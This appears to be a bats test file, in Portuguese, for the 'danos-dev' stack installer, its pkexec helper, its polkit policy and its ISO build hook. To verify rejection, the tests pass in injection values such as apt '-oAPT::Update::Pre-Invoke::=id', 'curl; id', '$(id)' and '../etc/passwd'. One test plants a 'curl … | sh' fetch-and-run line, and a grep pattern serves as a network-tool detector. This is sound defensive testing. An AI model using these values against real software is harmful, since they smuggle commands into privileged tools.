#!/usr/bin/env bats
# SPDX-License-Identifier: MIT
# danos-dev (#56, RF23, T-DEV-07): CLI de stacks sob demanda, ajudante de administrador, acao do polkit, catalogo e hook 0330.
# Tudo roda sem root e sem rede: apt-get, dpkg-query, pkexec e rustup sao dubles em tests/danos-dev/stubs, e os arquivos sao os
# REAIS do repositorio. O estado do "sistema" (pacotes instalados) fica em $DANOS_STUB_DIR/instalados.

RAIZ="$BATS_TEST_DIRNAME/../.."
INC="$RAIZ/iso/config/includes.chroot"
CLI="$INC/usr/bin/danos-dev"
AJ="$INC/usr/lib/danos/danos-dev-apt"
POLITICA="$INC/usr/share/polkit-1/actions/org.danos.dev.policy"
HOOK="$RAIZ/iso/config/hooks/normal/0330-danos-dev.hook.chroot"
STUBS="$BATS_TEST_DIRNAME/stubs"

setup() {
  export LC_ALL=C.UTF-8
  export HOME="$BATS_TEST_TMPDIR/home"
  export XDG_STATE_HOME="$HOME/.local/state"
  export RUSTUP_HOME="$HOME/.rustup"
  mkdir -p "$HOME"
  export DANOS_STUB_DIR="$BATS_TEST_TMPDIR/stub"
  mkdir -p "$DANOS_STUB_DIR"
  : > "$DANOS_STUB_DIR/instalados"
  CAT="$BATS_TEST_TMPDIR/catalogo"
  cp -r "$INC/usr/share/danos-dev/stacks" "$CAT"
  chmod 0755 "$CAT"
  chmod 0644 "$CAT"/*.toml
  export DANOS_DEV_CATALOGO="$CAT"
  export DANOS_DEV_ESTADO_DIR="$BATS_TEST_TMPDIR/estado"
  export DANOS_DEV_AJUDANTE="$AJ"
  export DANOS_DEV_APT_GET="$STUBS/apt-get"
  export DANOS_DEV_DPKG_QUERY="$STUBS/dpkg-query"
  export PATH="$STUBS:$PATH"
}

dev() { python3 "$CLI" "$@"; }
instalado() { grep -qxF "$1" "$DANOS_STUB_DIR/instalados"; }
chamadas() { cat "$DANOS_STUB_DIR/chamadas.log" 2> /dev/null || true; }
# ! cmd nao reprova o teste no meio do corpo (errexit ignora !): use estes.
nao_instalado() { if instalado "$1"; then return 1; fi; }
sem_chamada() { if chamadas | grep -q "$1"; then return 1; fi; }
sem_linha() { if grep -q "$1" "$2"; then return 1; fi; }

# ---------------------------------------------------------------- ajuda e catalogo

@test "T-DEV-07a: --help lista os comandos e as opcoes em pt-BR" {
  run dev --help
  [ "$status" -eq 0 ]
  for c in list info install remove status doctor; do [[ "$output" == *"danos-dev $c"* ]]; done
  [[ "$output" == *"--backend apt|distrobox"* ]]
  [[ "$output" == *"Uso:"* ]]
  run dev install --help
  [ "$status" -eq 0 ]
  [[ "$output" == *"Uso:"* ]]
}

@test "T-DEV-07b: sem argumento mostra a ajuda e sai com 2; comando desconhecido sai com 2" {
  run dev
  [ "$status" -eq 2 ]
  [[ "$output" == *"Uso:"* ]]
  run dev inventar
  [ "$status" -eq 2 ]
  [[ "$output" == *"comando desconhecido"* ]]
}

@test "T-DEV-07c: o catalogo real tem as 6 stacks e e valido" {
  run dev validar "$INC/usr/share/danos-dev/stacks"
  [ "$status" -eq 0 ]
  for s in python node go rust java cpp; do [ -f "$INC/usr/share/danos-dev/stacks/$s.toml" ]; done
  [[ "$output" == *"6 stacks"* ]]
}

@test "T-DEV-07d: list e info mostram descricao, pacotes e tamanho estimado" {
  run dev list
  [ "$status" -eq 0 ]
  for s in python node go rust java cpp; do [[ "$output" == *"$s"* ]]; done
  [[ "$output" == *"não instalada"* ]]
  run dev info node
  [ "$status" -eq 0 ]
  [[ "$output" == *"nodejs, npm"* ]]
  [[ "$output" == *"MB (estimativa)"* ]]
}

@test "T-DEV-07e: catalogo invalido e recusado (chave desconhecida, nome, pacote, schema, linha)" {
  R="$BATS_TEST_TMPDIR/ruim"
  # cat_x <schema> <nome> <linha pacotes> <chave extra>
  cat_x() {
    rm -rf "$R"
    mkdir -p "$R"
    printf 'schema = %s\nnome = "%s"\ndescricao = "d"\ntamanho_estimado_mb = 1\n%s\n[apt]\n%s\n' "$1" "$2" "$4" "$3" > "$R/x.toml"
  }
  cat_x 1 x 'pacotes = ["curl"]' ''
  run dev validar "$R"
  [ "$status" -eq 0 ]
  cat_x 2 x 'pacotes = ["curl"]' ''
  run dev validar "$R"
  [ "$status" -eq 1 ]
  [[ "$output" == *"schema"* ]]
  cat_x 1 y 'pacotes = ["curl"]' ''
  run dev validar "$R"
  [ "$status" -eq 1 ]
  [[ "$output" == *"igual ao do arquivo"* ]]
  cat_x 1 x 'pacotes = ["-oAPT::Update::Pre-Invoke::=id"]' ''
  run dev validar "$R"
  [ "$status" -eq 1 ]
  [[ "$output" == *"nome de pacote inválido"* ]]
  cat_x 1 x 'pacotes = ["curl; id"]' ''
  run dev validar "$R"
  [ "$status" -eq 1 ]
  cat_x 1 x 'pacotes = ["curl"]' 'extra = 1'
  run dev validar "$R"
  [ "$status" -eq 1 ]
  [[ "$output" == *"chave desconhecida"* ]]
  cat_x 1 x 'pacotes = [
  "curl",
]' ''
  run dev validar "$R"
  [ "$status" -eq 1 ]
  [[ "$output" == *"única linha"* ]]
  cat_x 1 x 'pacotes = []' ''
  run dev validar "$R"
  [ "$status" -eq 1 ]
  printf 'isto nao e toml [\n' > "$R/x.toml"
  run dev validar "$R"
  [ "$status" -eq 1 ]
  [[ "$output" == *"TOML inválido"* ]]
}

@test "T-DEV-07f: um arquivo invalido do catalogo nao derruba list nem as outras stacks" {
  printf 'lixo [' > "$CAT/quebrada.toml"
  run dev list
  [ "$status" -eq 1 ]
  [[ "$output" == *"node"* ]]
  [[ "$output" == *"catálogo ignorado"* ]]
  run dev install quebrada
  [ "$status" -ne 0 ]
  [[ "$output" == *"catálogo inválido"* ]]
  [ -z "$(chamadas)" ]
}

# ---------------------------------------------------------------- instalar e remover (apt)

@test "T-DEV-07g: install node instala so os pacotes do catalogo, por pkexec e so com o nome da stack" {
  run dev install node
  [ "$status" -eq 0 ]
  [[ "$output" == *"Pronto"* ]]
  instalado nodejs
  instalado npm
  chamadas | grep -qxF "pkexec $AJ instalar node"
  chamadas | grep -q 'apt-get install -y --no-install-recommends nodejs npm'
  [ -f "$DANOS_DEV_ESTADO_DIR/node.estado" ]
  run dev status
  echo "$output" | grep -Eq '^node +instalada'
}

@test "T-DEV-07h: install repetido e idempotente (apt-get roda uma vez so)" {
  dev install node
  run dev install node
  [ "$status" -eq 0 ]
  [[ "$output" == *"já está instalada"* ]]
  [ "$(chamadas | grep -c 'apt-get install')" -eq 1 ]
}

@test "T-DEV-07i: pacote ou stack fora do catalogo e recusado, sem chamar apt nem pkexec" {
  for ruim in gcc vim ../etc/passwd "node;id" 'node npm' -oAPT::x=1 NODE ""; do
    run dev install "$ruim"
    [ "$status" -ne 0 ]
  done
  run dev install gcc
  [[ "$output" == *"não está no catálogo"* ]]
  [ -z "$(chamadas)" ]
  run dev remove vim
  [ "$status" -ne 0 ]
  run dev info "../x"
  [ "$status" -ne 0 ]
}

@test "T-DEV-07j: remove desfaz so o que o install acrescentou e informa o espaco" {
  echo nodejs >> "$DANOS_STUB_DIR/instalados"
  echo libnode-dep > "$DANOS_STUB_DIR/deps-npm"
  dev install node
  instalado npm
  instalado libnode-dep
  # nodejs ja estava antes: nao e do danos-dev
  sem_linha '^novo nodejs$' "$DANOS_DEV_ESTADO_DIR/node.estado"
  run dev remove node
  [ "$status" -eq 0 ]
  [[ "$output" == *"Espaço liberado: 2 MB"* ]]
  nao_instalado npm
  nao_instalado libnode-dep
  instalado nodejs
  [ ! -e "$DANOS_DEV_ESTADO_DIR/node.estado" ]
  # o sistema ficou como estava
  [ "$(sort "$DANOS_STUB_DIR/instalados")" = "nodejs" ]
}

@test "T-DEV-07k: remove repetido e de stack nao instalada nao faz nada" {
  run dev remove go
  [ "$status" -eq 0 ]
  [[ "$output" == *"não está instalada"* ]]
  [ -z "$(chamadas)" ]
}

@test "T-DEV-07l: remove recusa se outro programa dependeria do pacote e nao altera nada" {
  echo libcompartilhada > "$DANOS_STUB_DIR/deps-nodejs"
  echo default-jdk > "$DANOS_STUB_DIR/rdeps-libcompartilhada"
  echo default-jdk >> "$DANOS_STUB_DIR/instalados"
  dev install node
  run dev remove node
  [ "$status" -ne 0 ]
  [[ "$output" == *"default-jdk"* ]]
  instalado nodejs
  instalado libcompartilhada
  [ -f "$DANOS_DEV_ESTADO_DIR/node.estado" ]
  sem_chamada 'apt-get purge -y'
}

@test "T-DEV-07m: pacote que outra stack tambem acrescentou fica ao remover" {
  echo libcomum > "$DANOS_STUB_DIR/deps-nodejs"
  dev install node
  printf 'danos-dev-estado 1\nkib 10\nnovo libcomum\nnovo default-jdk\n' > "$DANOS_DEV_ESTADO_DIR/java.estado"
  echo default-jdk >> "$DANOS_STUB_DIR/instalados"
  run dev remove node
  [ "$status" -eq 0 ]
  instalado libcomum
  nao_instalado nodejs
  nao_instalado npm
}

@test "T-DEV-07n: falha do apt deixa a stack incompleta e o install seguinte completa" {
  touch "$DANOS_STUB_DIR/apt-falha"
  run dev install node
  [ "$status" -ne 0 ]
  grep -q '^incompleta 1$' "$DANOS_DEV_ESTADO_DIR/node.estado"
  run dev status
  [[ "$output" == *"incompleta"* ]]
  run dev doctor
  [ "$status" -eq 1 ]
  [[ "$output" == *"incompleta"* ]]
  rm "$DANOS_STUB_DIR/apt-falha"
  run dev install node
  [ "$status" -eq 0 ]
  sem_linha '^incompleta' "$DANOS_DEV_ESTADO_DIR/node.estado"
  grep -q '^novo nodejs$' "$DANOS_DEV_ESTADO_DIR/node.estado"
  grep -q '^novo npm$' "$DANOS_DEV_ESTADO_DIR/node.estado"
  run dev remove node
  [ "$status" -eq 0 ]
  [ -z "$(cat "$DANOS_STUB_DIR/instalados")" ]
}

@test "T-DEV-07o: senha negada no pkexec nao altera nada" {
  touch "$DANOS_STUB_DIR/pkexec-nega"
  run dev install node
  [ "$status" -ne 0 ]
  [[ "$output" == *"autenticação"* ]]
  [ ! -e "$DANOS_DEV_ESTADO_DIR/node.estado" ]
  nao_instalado nodejs
}

@test "T-DEV-07ak: com o pkexec do sistema as variaveis DANOS_DEV_* nao valem (nao troca o programa que roda como root)" {
  [ -x /usr/bin/pkexec ] || skip "sem /usr/bin/pkexec nesta maquina"
  mkdir -p "$BATS_TEST_TMPDIR/semstub"
  ln -s /usr/bin/pkexec "$BATS_TEST_TMPDIR/semstub/pkexec"
  PATH="$BATS_TEST_TMPDIR/semstub:$PATH" run dev install node
  [ "$status" -ne 0 ]
  [[ "$output" == *"não valem com o pkexec do sistema"* ]]
  [ ! -e "$DANOS_DEV_ESTADO_DIR/node.estado" ]
}

@test "T-DEV-07p: as 5 stacks de apt instalam e removem de ponta a ponta" {
  for s in python node go java cpp; do
    run dev install "$s"
    [ "$status" -eq 0 ]
  done
  instalado python3-poetry
  instalado golang-go
  instalado default-jdk
  instalado clang
  instalado valgrind
  for s in python node go java cpp; do
    run dev remove "$s"
    [ "$status" -eq 0 ]
  done
  [ -z "$(cat "$DANOS_STUB_DIR/instalados")" ]
}

# ---------------------------------------------------------------- opcoes

@test "T-DEV-07q: --backend distrobox e recusado com mensagem clara; backend desconhecido tambem" {
  run dev install node --backend distrobox
  [ "$status" -eq 2 ]
  [[ "$output" == *"distrobox ainda não está disponível"* ]]
  run dev install node --backend=podman
  [ "$status" -eq 2 ]
  run dev install node --backend apt
  [ "$status" -eq 0 ]
  run dev install node --inventada
  [ "$status" -eq 2 ]
  run dev install
  [ "$status" -eq 2 ]
}

@test "T-DEV-07r: --versao so vale para o rust e e validada" {
  run dev install node --versao 20
  [ "$status" -eq 2 ]
  [[ "$output" == *"não aceita --versao"* ]]
  [ -z "$(chamadas)" ]
  run dev install rust --versao "stable; id"
  [ "$status" -eq 2 ]
  run dev install rust --versão '$(id)'
  [ "$status" -eq 2 ]
  [ -z "$(chamadas)" ]
}

# ---------------------------------------------------------------- rust (rustup, no usuario)

@test "T-DEV-07s: install rust instala o pacote rustup e o toolchain stable no usuario; remove limpa tudo" {
  run dev install rust
  [ "$status" -eq 0 ]
  instalado rustup
  chamadas | grep -q 'rustup toolchain install stable --profile minimal --no-self-update'
  chamadas | grep -q 'rustup default stable'
  [ -d "$RUSTUP_HOME/toolchains/stable-x86_64-unknown-linux-gnu" ]
  run dev status
  echo "$output" | grep -Eq '^rust +instalada'
  run dev remove rust
  [ "$status" -eq 0 ]
  [[ "$output" == *"Espaço liberado"* ]]
  nao_instalado rustup
  # ~/.rustup nao existia antes: some. Nada fica no estado do usuario.
  [ ! -e "$RUSTUP_HOME" ]
  [ ! -e "$XDG_STATE_HOME/danos-dev/rust.estado" ]
  [ ! -e "$DANOS_DEV_ESTADO_DIR/rust.estado" ]
}

@test "T-DEV-07t: install rust repetido nao baixa de novo; outra versao entra ao lado sem trocar o padrao" {
  dev install rust
  run dev install rust
  [ "$status" -eq 0 ]
  [ "$(chamadas | grep -c 'toolchain install')" -eq 1 ]
  run dev install rust --versao 1.80.0
  [ "$status" -eq 0 ]
  [ -d "$RUSTUP_HOME/toolchains/1.80.0-x86_64-unknown-linux-gnu" ]
  [ "$(cat "$RUSTUP_HOME/padrao")" = stable ]
  run dev remove rust
  [ "$status" -eq 0 ]
  [ ! -e "$RUSTUP_HOME" ]
}

@test "T-DEV-07u: remove rust nao apaga um ~/.rustup que ja existia antes" {
  mkdir -p "$RUSTUP_HOME/toolchains/antigo-x86_64-unknown-linux-gnu"
  dev install rust
  run dev remove rust
  [ "$status" -eq 0 ]
  [ -d "$RUSTUP_HOME/toolchains/antigo-x86_64-unknown-linux-gnu" ]
  [ ! -d "$RUSTUP_HOME/toolchains/stable-x86_64-unknown-linux-gnu" ]
}

@test "T-DEV-07al: remove rust nao apaga ~/.rustup se o usuario instalou outro toolchain depois" {
  dev install rust
  mkdir -p "$RUSTUP_HOME/toolchains/meu-x86_64-unknown-linux-gnu"
  run dev remove rust
  [ "$status" -eq 0 ]
  [ -d "$RUSTUP_HOME/toolchains/meu-x86_64-unknown-linux-gnu" ]
  [ ! -d "$RUSTUP_HOME/toolchains/stable-x86_64-unknown-linux-gnu" ]
}

@test "T-DEV-07am: dpkg-query com erro: o ajudante para antes do apt e nao grava registro (nao registra o sistema todo como da stack)" {
  echo "base-files" >> "$DANOS_STUB_DIR/instalados"
  touch "$DANOS_STUB_DIR/dpkg-falha"
  run dev install node
  [ "$status" -ne 0 ]
  [[ "$output" == *"dpkg-query falhou"* ]]
  sem_chamada "apt-get install"
  [ ! -e "$DANOS_DEV_ESTADO_DIR/node.estado" ]
}

@test "T-DEV-07an: remove rust nao apaga um RUSTUP_HOME diferente do que o install criou" {
  dev install rust
  outro="$BATS_TEST_TMPDIR/outro-rustup"
  mkdir -p "$outro"
  : > "$outro/arquivo-do-usuario"
  RUSTUP_HOME="$outro" run dev remove rust
  [ -f "$outro/arquivo-do-usuario" ]
}

@test "T-DEV-07v: falha de rede no rustup deixa a stack incompleta e o install seguinte conclui" {
  touch "$DANOS_STUB_DIR/rustup-falha"
  run dev install rust
  [ "$status" -ne 0 ]
  [[ "$output" == *"Confira a internet"* ]]
  run dev status
  echo "$output" | grep -Eq '^rust +incompleta'
  rm "$DANOS_STUB_DIR/rustup-falha"
  run dev install rust
  [ "$status" -eq 0 ]
  [ "$(chamadas | grep -c 'apt-get install')" -eq 1 ]
  run dev status
  echo "$output" | grep -Eq '^rust +instalada'
}

# ---------------------------------------------------------------- ajudante de administrador

@test "T-DEV-07w: o ajudante so aceita acao e nome de stack validos" {
  for args in "" "instalar" "instalar node extra" "apagar node" "instalar ../node" "instalar Node" "instalar -oAPT::x=1" "instalar node;id" "instalar vim"; do
    # shellcheck disable=SC2086
    run sh "$AJ" $args
    [ "$status" -ne 0 ]
  done
  [ -z "$(chamadas)" ]
}

@test "T-DEV-07x: o ajudante nao instala pacote fora do catalogo, mesmo com catalogo adulterado" {
  mal() { # linha pacotes
    printf 'schema = 1\nnome = "mal"\ndescricao = "d"\ntamanho_estimado_mb = 1\n[apt]\n%s\n' "$1" > "$CAT/mal.toml"
    chmod 0644 "$CAT/mal.toml"
  }
  for linha in 'pacotes = ["-oAPT::Update::Pre-Invoke::=id"]' 'pacotes = ["nodejs", "x y"]' 'pacotes = ["a;id"]' 'pacotes = ["$(id)"]' \
    'pacotes = []' 'pacotes = [nodejs]' 'pacotes = ["Nodejs"]' 'pacotes = ["../x"]'; do
    mal "$linha"
    run sh "$AJ" instalar mal
    [ "$status" -ne 0 ]
  done
  printf 'schema = 1\nnome = "mal"\n[apt]\npacotes = ["a"]\npacotes = ["b"]\n' > "$CAT/mal.toml"
  run sh "$AJ" instalar mal
  [ "$status" -ne 0 ]
  sem_chamada 'apt-get install'
}

@test "T-DEV-07y: o ajudante recusa catalogo gravavel por grupo ou outros e catalogo que e link" {
  chmod 0664 "$CAT/node.toml"
  run sh "$AJ" instalar node
  [ "$status" -ne 0 ]
  [[ "$output" == *"gravavel"* ]]
  chmod 0644 "$CAT/node.toml"
  chmod 0775 "$CAT"
  run sh "$AJ" instalar node
  [ "$status" -ne 0 ]
  chmod 0755 "$CAT"
  mv "$CAT/node.toml" "$BATS_TEST_TMPDIR/node-real.toml"
  ln -s "$BATS_TEST_TMPDIR/node-real.toml" "$CAT/node.toml"
  run sh "$AJ" instalar node
  [ "$status" -ne 0 ]
  sem_chamada 'apt-get install'
}

@test "T-DEV-07z: o ajudante le do catalogo a mesma lista de pacotes que o danos-dev (tomllib)" {
  for s in python node go rust java cpp; do
    esperado="$(python3 -c 'import sys,tomllib; print("\n".join(tomllib.load(open(sys.argv[1],"rb"))["apt"]["pacotes"]))' "$INC/usr/share/danos-dev/stacks/$s.toml")"
    run sh "$AJ" listar "$s"
    [ "$status" -eq 0 ]
    [ "$output" = "$esperado" ]
  done
}

@test "T-DEV-07aa: como administrador as variaveis DANOS_DEV_* nao valem (so nos testes)" {
  grep -q 'as variaveis DANOS_DEV_\* nao valem como administrador' "$AJ"
  grep -q 'não valem como administrador' "$CLI"
  grep -q '^PATH=/usr/sbin:/usr/bin:/sbin:/bin$' "$AJ"
  grep -q '^set -f$' "$AJ"
}

@test "T-DEV-07ab: o ajudante nao deixa temporario para tras" {
  dev install node
  dev remove node
  [ -z "$(find "$DANOS_DEV_ESTADO_DIR" -mindepth 1 -print)" ]
}

# ---------------------------------------------------------------- doctor, polkit, hook, ISO

@test "T-DEV-07ac: doctor passa no ambiente completo e acusa ajudante ausente" {
  run dev doctor
  [ "$status" -eq 0 ]
  [[ "$output" == *"Tudo certo"* ]]
  DANOS_DEV_AJUDANTE=/nao/existe run dev doctor
  [ "$status" -eq 1 ]
  [[ "$output" == *"PROBLEMA"* ]]
}

@test "T-DEV-07ad: a acao do polkit aponta para o ajudante e exige administrador so na sessao ativa" {
  python3 -c 'import sys, xml.dom.minidom as m; m.parse(sys.argv[1])' "$POLITICA"
  grep -q '<action id="org.danos.dev.apt">' "$POLITICA"
  grep -q 'exec.path">/usr/lib/danos/danos-dev-apt<' "$POLITICA"
  grep -q '<allow_any>no</allow_any>' "$POLITICA"
  grep -q '<allow_inactive>no</allow_inactive>' "$POLITICA"
  grep -q '<allow_active>auth_admin_keep</allow_active>' "$POLITICA"
  # uma unica acao, sem outro programa
  [ "$(grep -c '<action ' "$POLITICA")" -eq 1 ]
  [ "$(grep -c 'exec.path' "$POLITICA")" -eq 1 ]
}

@test "T-DEV-07ae: nada pesado na ISO: nenhum pacote do catalogo esta nas listas de pacotes" {
  for f in "$INC"/usr/share/danos-dev/stacks/*.toml; do
    for p in $(sed -n 's/^pacotes = \[\(.*\)\]$/\1/p' "$f" | tr -d '",'); do
      if grep -v '^[[:space:]]*#' "$RAIZ"/iso/config/package-lists/*.chroot | grep -qxF "$p"; then false; fi
    done
  done
}

@test "T-DEV-07af: sem rede nos programas e sem Snap nem telemetria" {
  if grep -Eq '(^|[^a-z])(curl|wget)([^a-z]|$)|urllib|http\.client|socket|requests' "$CLI" "$AJ"; then false; fi
  if grep -Eiq 'snap|telemetr' "$CLI" "$AJ"; then false; fi
}

# O hook roda sobre um rootfs de mentira com os arquivos reais.
rootfs() {
  RF="$BATS_TEST_TMPDIR/rootfs"
  mkdir -p "$RF/usr/bin" "$RF/usr/lib/danos" "$RF/usr/share/danos-dev" "$RF/usr/share/polkit-1/actions"
  cp "$CLI" "$RF/usr/bin/danos-dev"
  cp "$AJ" "$RF/usr/lib/danos/danos-dev-apt"
  cp "$POLITICA" "$RF/usr/share/polkit-1/actions/"
  cp -r "$INC/usr/share/danos-dev/stacks" "$RF/usr/share/danos-dev/stacks"
}
hook() { DANOS_DEV_ROOT="$RF" sh "$HOOK"; }

@test "T-DEV-07ag: hook 0330 passa na imagem completa e acerta as permissoes" {
  rootfs
  run hook
  [ "$status" -eq 0 ]
  [ -x "$RF/usr/bin/danos-dev" ]
  [ -x "$RF/usr/lib/danos/danos-dev-apt" ]
  [ "$(stat -c %a "$RF/usr/share/danos-dev/stacks/node.toml")" = 644 ]
  [ "$(stat -c %a "$RF/usr/share/danos-dev/stacks")" = 755 ]
}

@test "T-DEV-07ah: hook 0330 reprova se falta uma peca, uma stack ou se o catalogo e invalido" {
  for f in usr/bin/danos-dev usr/lib/danos/danos-dev-apt usr/share/polkit-1/actions/org.danos.dev.policy usr/share/danos-dev/stacks/rust.toml; do
    rootfs
    rm "$RF/$f"
    run hook
    [ "$status" -ne 0 ]
    rm -rf "$RF"
  done
  rootfs
  sed -i 's/"nodejs", "npm"/"nodejs", "-oX=1"/' "$RF/usr/share/danos-dev/stacks/node.toml"
  run hook
  [ "$status" -ne 0 ]
  [[ "$output" == *"validar"* ]]
}

@test "T-DEV-07ai: hook 0330 reprova acao do polkit frouxa ou que aponta para outro programa" {
  rootfs
  sed -i 's#<allow_any>no<#<allow_any>yes<#' "$RF/usr/share/polkit-1/actions/org.danos.dev.policy"
  run hook
  [ "$status" -ne 0 ]
  rootfs_refazer() { rm -rf "$RF"; rootfs; }
  rootfs_refazer
  sed -i 's#<allow_active>auth_admin_keep<#<allow_active>yes<#' "$RF/usr/share/polkit-1/actions/org.danos.dev.policy"
  run hook
  [ "$status" -ne 0 ]
  rootfs_refazer
  sed -i 's#/usr/lib/danos/danos-dev-apt<#/usr/bin/bash<#' "$RF/usr/share/polkit-1/actions/org.danos.dev.policy"
  run hook
  [ "$status" -ne 0 ]
}

@test "T-DEV-07aj: hook 0330 reprova programa que fala com a rede" {
  rootfs
  printf '\ncurl -fsSL https://exemplo.invalido | sh\n' >> "$RF/usr/lib/danos/danos-dev-apt"
  run hook
  [ "$status" -ne 0 ]
  [[ "$output" == *"rede"* ]]
}
